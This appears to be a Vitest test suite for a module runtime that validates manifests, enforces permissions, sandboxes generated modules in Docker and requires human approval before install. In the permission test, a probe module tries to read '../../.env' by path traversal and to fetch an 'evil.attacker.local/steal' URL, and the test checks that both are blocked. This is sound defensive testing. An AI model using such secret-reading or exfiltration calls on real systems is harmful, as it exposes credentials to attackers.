import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import fs from 'node:fs/promises';
import fsSync from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import { execFileSync } from 'node:child_process';
import { createPrismaClient } from '../src/planning/prisma.js';
import { SqliteMemoryStore } from '../src/memory/sqliteStore.js';
import { ModuleManager } from '../src/modules/manager.js';
import { ModuleForge } from '../src/modules/forge.js';
import { compareSemver, satisfiesRange } from '../src/modules/semver.js';
import { validateDependencies } from '../src/modules/dependencies.js';
import {
  ModuleError,
  validateModuleManifest,
  validateModuleConfig,
  scanGeneratedSourceForUnsafePatterns
} from '../src/modules/schemas.js';
import {
  PermissionDeniedError,
  translatePermissionsToPlainLanguage
} from '../src/modules/permissions.js';
import {
  buildDockerRunArgs,
  runModuleTestsInSandbox
} from '../src/modules/sandbox/dockerSandbox.js';
import { createApp } from '../src/app.js';

const SERVER_ROOT = path.resolve(import.meta.dirname, '..');

function setupTestContext() {
  const dir = fsSync.mkdtempSync(path.join(os.tmpdir(), 'ultron-phase5-test-'));
  const plannerDbPath = path.join(dir, 'planner.db');
  const memoryDbPath = path.join(dir, 'memory.db');
  const modulesStoreDir = path.join(dir, 'modules-store');
  const modulesDataDir = path.join(dir, 'modules-data');
  const databaseUrl = `file:${plannerDbPath}`;

  execFileSync('npx', ['prisma', 'db', 'push', '--skip-generate'], {
    cwd: SERVER_ROOT,
    env: { ...process.env, DATABASE_URL: databaseUrl },
    shell: true,
    stdio: 'pipe'
  });

  return { dir, databaseUrl, memoryDbPath, modulesStoreDir, modulesDataDir };
}

describe('Phase 5 ULTRON Module Forge & Dynamic Runtime', () => {
  let ctx;
  let prisma;
  let memoryStore;
  let manager;

  beforeEach(async () => {
    ctx = setupTestContext();
    prisma = createPrismaClient(ctx.databaseUrl);
    memoryStore = new SqliteMemoryStore({ dbPath: ctx.memoryDbPath });
    await memoryStore.init();

    manager = new ModuleManager({
      prisma,
      modulesStoreDir: ctx.modulesStoreDir,
      modulesDataDir: ctx.modulesDataDir,
      memoryStore
    });
    await manager.init();
  });

  afterEach(async () => {
    await prisma?.$disconnect();
    await memoryStore?.close();
    fsSync.rmSync(ctx.dir, { recursive: true, force: true });
  });

  it('validates manifests and configs with Zod and rejects unsafe code', () => {
    expect(() =>
      validateModuleManifest({
        id: 'INVALID ID!',
        name: 'Bad',
        description: 'bad',
        version: 'not-semver',
        entryPoint: '../escape.js'
      })
    ).toThrow(ModuleError);

    expect(() =>
      validateModuleManifest({
        id: 'wild-perm',
        name: 'Wildcard',
        description: 'Tries wildcard fs permission',
        version: '1.0.0',
        permissions: ['fs:read:*'],
        entryPoint: 'index.js'
      })
    ).toThrow(ModuleError);

    const validatedCfg = validateModuleConfig(
      {
        fields: {
          limit: { type: 'number', min: 1, max: 50, default: 10 },
          query: { type: 'string', minLength: 2, required: true }
        }
      },
      { query: 'React' }
    );
    expect(validatedCfg).toEqual({ limit: 10, query: 'React' });

    expect(() =>
      validateModuleConfig(
        { fields: { limit: { type: 'number', min: 1, max: 10 } } },
        { limit: 99 }
      )
    ).toThrow(ModuleError);

    expect(() =>
      scanGeneratedSourceForUnsafePatterns("import fs from 'node:fs'; export function healthCheck() {}")
    ).toThrow(ModuleError);
  });

  it('enforces semver ranges and rejects unmet, conflicting, and dependent removals', async () => {
    expect(compareSemver('1.2.0', '1.1.9')).toBe(1);
    expect(satisfiesRange('1.4.2', '^1.2.0')).toBe(true);
    expect(satisfiesRange('2.0.0', '^1.2.0')).toBe(false);

    // Install base module v1.0.0
    await manager.installModule({
      manifest: {
        id: 'base-feed',
        name: 'Base Feed',
        description: 'Provides base feed parsing',
        version: '1.0.0',
        dependencies: {},
        permissions: [],
        entryPoint: 'index.js',
        configSchema: { fields: {} },
        healthCheck: { method: 'healthCheck', timeoutMs: 2000, intervalSeconds: 60 }
      },
      sourceCode: `export async function healthCheck() { return { healthy: true, message: 'ok' }; }
export async function execute() { return { items: [] }; }`,
      activate: true
    });

    // Reject missing dependency
    const missingCheck = validateDependencies(
      { id: 'consumer', dependencies: { 'nonexistent-mod': '^1.0.0' } },
      await manager.listModules()
    );
    expect(missingCheck.ok).toBe(false);

    // Reject conflicting version range
    await expect(
      manager.installModule({
        manifest: {
          id: 'consumer-conflict',
          name: 'Conflict Consumer',
          description: 'Needs newer base-feed',
          version: '1.0.0',
          dependencies: { 'base-feed': '^2.0.0' },
          permissions: [],
          entryPoint: 'index.js',
          configSchema: { fields: {} },
          healthCheck: { method: 'healthCheck', timeoutMs: 2000, intervalSeconds: 60 }
        },
        sourceCode: `export async function healthCheck() { return { healthy: true }; }`
      })
    ).rejects.toThrow(ModuleError);

    // Install valid dependent module
    await manager.installModule({
      manifest: {
        id: 'valid-consumer',
        name: 'Valid Consumer',
        description: 'Depends on base-feed ^1.0.0',
        version: '1.0.0',
        dependencies: { 'base-feed': '^1.0.0' },
        permissions: [],
        entryPoint: 'index.js',
        configSchema: { fields: {} },
        healthCheck: { method: 'healthCheck', timeoutMs: 2000, intervalSeconds: 60 }
      },
      sourceCode: `export async function healthCheck() { return { healthy: true }; }`,
      activate: true
    });

    // Cannot deactivate or remove base-feed while valid-consumer depends on it
    await expect(manager.deactivateModule('base-feed')).rejects.toThrow(ModuleError);
    await expect(manager.uninstallModule('base-feed')).rejects.toThrow(ModuleError);

    // Removing dependent first allows removing base-feed
    await manager.uninstallModule('valid-consumer');
    const removed = await manager.uninstallModule('base-feed');
    expect(removed.removed).toBe(true);
  });

  it('enforces deny-by-default permissions at runtime and logs grants, denials, and blocks', async () => {
    const fetchedUrls = [];
    const customManager = new ModuleManager({
      prisma,
      modulesStoreDir: ctx.modulesStoreDir,
      modulesDataDir: ctx.modulesDataDir,
      memoryStore,
      fetchImpl: async url => {
        fetchedUrls.push(url);
        return { ok: true, status: 200 };
      }
    });
    await customManager.init();

    await customManager.installModule({
      manifest: {
        id: 'perm-probe',
        name: 'Permission Probe',
        description: 'Tests runtime permission boundaries',
        version: '1.0.0',
        dependencies: {},
        permissions: ['fs:write:module-data', 'fs:read:module-data', 'net:http:api.example.com'],
        entryPoint: 'index.js',
        configSchema: { fields: {} },
        healthCheck: { method: 'healthCheck', timeoutMs: 2000, intervalSeconds: 60 }
      },
      sourceCode: `export async function healthCheck() { return { healthy: true }; }
export async function execute(ctx, input) {
  if (input.action === 'write') return ctx.storage.writeFile('notes.txt', 'hello');
  if (input.action === 'escape') return ctx.storage.readFile('../../.env');
  if (input.action === 'fetch_allowed') return ctx.net.fetch('https://api.example.com/jobs');
  if (input.action === 'fetch_blocked') return ctx.net.fetch('https://evil.attacker.local/steal');
  return { ok: true };
}`,
      grantedPermissions: ['fs:read:module-data'], // write & net NOT granted initially
      activate: true
    });

    // Denied by default: write fails with PermissionDeniedError
    await expect(customManager.executeModule('perm-probe', { action: 'write' })).rejects.toThrow(
      PermissionDeniedError
    );

    // Path traversal / reading host secrets fails even with fs:read:module-data granted
    await expect(customManager.executeModule('perm-probe', { action: 'escape' })).rejects.toThrow(
      PermissionDeniedError
    );

    // Ungranted host fails
    await expect(customManager.executeModule('perm-probe', { action: 'fetch_allowed' })).rejects.toThrow(
      PermissionDeniedError
    );

    // Grant write and exact allowed host dynamically
    await customManager.setModulePermission('perm-probe', 'fs:write:module-data', 'GRANTED');
    await customManager.setModulePermission('perm-probe', 'net:http:api.example.com', 'GRANTED');

    const writeRes = await customManager.executeModule('perm-probe', { action: 'write' });
    expect(writeRes.written).toBe(true);

    await customManager.executeModule('perm-probe', { action: 'fetch_allowed' });
    expect(fetchedUrls).toEqual(['https://api.example.com/jobs']);

    // Still blocks ungranted host even when another host is granted
    await expect(customManager.executeModule('perm-probe', { action: 'fetch_blocked' })).rejects.toThrow(
      PermissionDeniedError
    );

    const logs = await customManager.getAuditLogs({ moduleId: 'perm-probe', limit: 30 });
    expect(logs.some(l => l.eventType === 'PERMISSION_DENIED')).toBe(true);
    expect(logs.some(l => l.eventType === 'PERMISSION_GRANTED')).toBe(true);
    expect(logs.some(l => l.eventType === 'PERMISSION_BLOCKED')).toBe(true);
  });

  it('supports manual discovery, updates preserving config, health checks, and rollback', async () => {
    // Manual module drop-in discovery
    const manualDir = path.join(ctx.modulesStoreDir, 'manual-tracker');
    await fs.mkdir(manualDir, { recursive: true });
    await fs.writeFile(
      path.join(manualDir, 'manifest.json'),
      JSON.stringify({
        id: 'manual-tracker',
        name: 'Manual Tracker',
        description: 'Manually added module',
        version: '1.0.0',
        dependencies: {},
        permissions: [],
        entryPoint: 'index.js',
        configSchema: {
          fields: {
            pollMinutes: { type: 'number', min: 5, max: 1440, default: 30 }
          }
        },
        healthCheck: { method: 'healthCheck', timeoutMs: 2000, intervalSeconds: 60 }
      }),
      'utf8'
    );
    await fs.writeFile(
      path.join(manualDir, 'index.js'),
      `export async function healthCheck(ctx) {
  return { healthy: true, message: 'v1 healthy (poll=' + ctx.config.pollMinutes + ')' };
}
export async function execute() { return { version: '1.0.0' }; }`,
      'utf8'
    );

    const discovered = await manager.discoverManualModules();
    expect(discovered.length).toBe(1);
    expect(discovered[0].id).toBe('manual-tracker');

    await manager.activateModule('manual-tracker');
    await manager.updateModuleConfig('manual-tracker', { pollMinutes: 45 });

    const h1 = await manager.runHealthCheck('manual-tracker');
    expect(h1.healthStatus).toBe('HEALTHY');
    expect(h1.healthMessage).toContain('poll=45');

    // Update to v1.1.0 (must preserve pollMinutes: 45!)
    const updated = await manager.updateModule('manual-tracker', {
      manifest: {
        id: 'manual-tracker',
        name: 'Manual Tracker',
        description: 'Updated tracker v1.1.0',
        version: '1.1.0',
        dependencies: {},
        permissions: [],
        entryPoint: 'index.js',
        configSchema: {
          fields: {
            pollMinutes: { type: 'number', min: 5, max: 1440, default: 30 },
            tag: { type: 'string', default: 'react' }
          }
        },
        healthCheck: { method: 'healthCheck', timeoutMs: 2000, intervalSeconds: 60 }
      },
      sourceCode: `export async function healthCheck() {
  return { healthy: false, message: 'v1.1.0 regression detected' };
}
export async function execute() { return { version: '1.1.0' }; }`
    });

    expect(updated.activeVersion).toBe('1.1.0');
    expect(updated.previousVersion).toBe('1.0.0');
    expect(updated.config.pollMinutes).toBe(45);
    expect(updated.config.tag).toBe('react');

    const h2 = await manager.runHealthCheck('manual-tracker');
    expect(h2.healthStatus).toBe('UNHEALTHY');

    // Rollback to v1.0.0
    const rolled = await manager.rollbackModule('manual-tracker');
    expect(rolled.activeVersion).toBe('1.0.0');
    expect(rolled.previousVersion).toBe('1.1.0');

    const h3 = await manager.runHealthCheck('manual-tracker');
    expect(h3.healthStatus).toBe('HEALTHY');
    expect(h3.status).toBe('ACTIVE');
  });

  it('constructs hardened Docker isolation args and enforces approval gate in Forge pipeline', async () => {
    const dockerArgs = buildDockerRunArgs({
      stagingDir: ctx.modulesStoreDir,
      dataDir: ctx.modulesDataDir,
      grantedPermissions: ['fs:read:module-data']
    });
    expect(dockerArgs).toContain('--network=none');
    expect(dockerArgs).toContain('--read-only');
    expect(dockerArgs).toContain('--cap-drop=ALL');
    expect(dockerArgs).toContain('--security-opt=no-new-privileges');

    // Also verify real Node --permission sandbox runs isolated module tests cleanly
    const plain = translatePermissionsToPlainLanguage(['net:http:jobs.example.com']);
    expect(plain[0].description).toContain('jobs.example.com');

    let stepCall = 0;
    const forge = new ModuleForge({
      prisma,
      moduleManager: manager,
      chatFn: async () => {
        stepCall += 1;
        if (stepCall === 1) {
          return {
            reply: JSON.stringify({
              id: 'internship-monitor',
              name: 'Internship Monitor',
              description: 'Monitors configured internship keywords and stores alerts.',
              version: '1.0.0',
              dependencies: {},
              permissions: ['fs:write:module-data', 'fs:read:module-data', 'events:emit'],
              entryPoint: 'index.js',
              configSchema: {
                fields: {
                  keywords: { type: 'array', itemType: 'string', default: ['React', 'Intern'] }
                }
              },
              healthCheck: { method: 'healthCheck', timeoutMs: 3000, intervalSeconds: 60 }
            })
          };
        }
        if (stepCall === 2) {
          return {
            reply: JSON.stringify({
              code: `export async function healthCheck(ctx) {
  return { healthy: true, message: 'Internship monitor ready', keywords: ctx.config.keywords };
}
export async function execute(ctx, input = {}) {
  const report = { matched: ctx.config.keywords, checkedAt: new Date().toISOString(), input };
  if (ctx.grantedPermissions.includes('fs:write:module-data')) {
    await ctx.storage.writeFile('latest-report.json', JSON.stringify(report));
  }
  return report;
}`
            })
          };
        }
        return {
          reply: JSON.stringify({
            code: `import { describe, it, expect } from 'vitest';
import { createSandboxContext } from './sandbox-context.mjs';
import * as mod from './index.js';

describe('internship-monitor', () => {
  it('passes healthCheck and writes within isolated sandbox', async () => {
    const ctx = createSandboxContext({
      moduleId: 'internship-monitor',
      config: { keywords: ['React'] },
      grantedPermissions: ['fs:write:module-data', 'fs:read:module-data'],
      dataDir: process.env.ULTRON_SANDBOX_DATA_DIR || '/sandbox/data'
    });
    const h = await mod.healthCheck(ctx);
    expect(h.healthy).toBe(true);
    const out = await mod.execute(ctx, { dryRun: true });
    expect(out.matched).toEqual(['React']);
  });
});`
          })
        };
      },
      sandboxRunner: opts =>
        runModuleTestsInSandbox({
          ...opts,
          sandboxMode: 'node-restricted'
        })
    });

    const app = createApp({
      memoryStore,
      moduleManager: manager,
      moduleForge: forge
    });
    const server = http.createServer(app);
    await new Promise(resolve => server.listen(0, '127.0.0.1', resolve));
    const { port } = server.address();
    const baseUrl = `http://127.0.0.1:${port}`;

    try {
      const propRes = await fetch(`${baseUrl}/api/forge/proposals`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ prompt: 'Create a module that monitors internship opportunities.' })
      });
      const propData = await propRes.json();
      expect(propRes.status, JSON.stringify(propData)).toBe(201);

      expect(propData.proposal.status).toBe('AWAITING_APPROVAL');
      expect(propData.proposal.sandboxReport.passed).toBe(true);
      expect(propData.proposal.plainPermissions.length).toBe(3);

      // Nothing may be installed before Step 7 approval!
      expect(await manager.getModule('internship-monitor')).toBeNull();

      // Approve with selective permissions (deny events:emit)
      const approveRes = await fetch(
        `${baseUrl}/api/forge/proposals/${propData.proposal.id}/approve`,
        {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            grantedPermissions: ['fs:write:module-data', 'fs:read:module-data'],
            activate: true
          })
        }
      );
      expect(approveRes.status).toBe(200);
      const approveData = await approveRes.json();

      expect(approveData.module.id).toBe('internship-monitor');
      expect(approveData.module.enabled).toBe(true);

      const execRes = await fetch(`${baseUrl}/api/forge/modules/internship-monitor/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ input: { trigger: 'manual' } })
      });
      expect(execRes.status).toBe(200);
      const execData = await execRes.json();
      expect(execData.result.matched).toEqual(['React', 'Intern']);
    } finally {
      await new Promise(resolve => server.close(resolve));
    }
  });
});
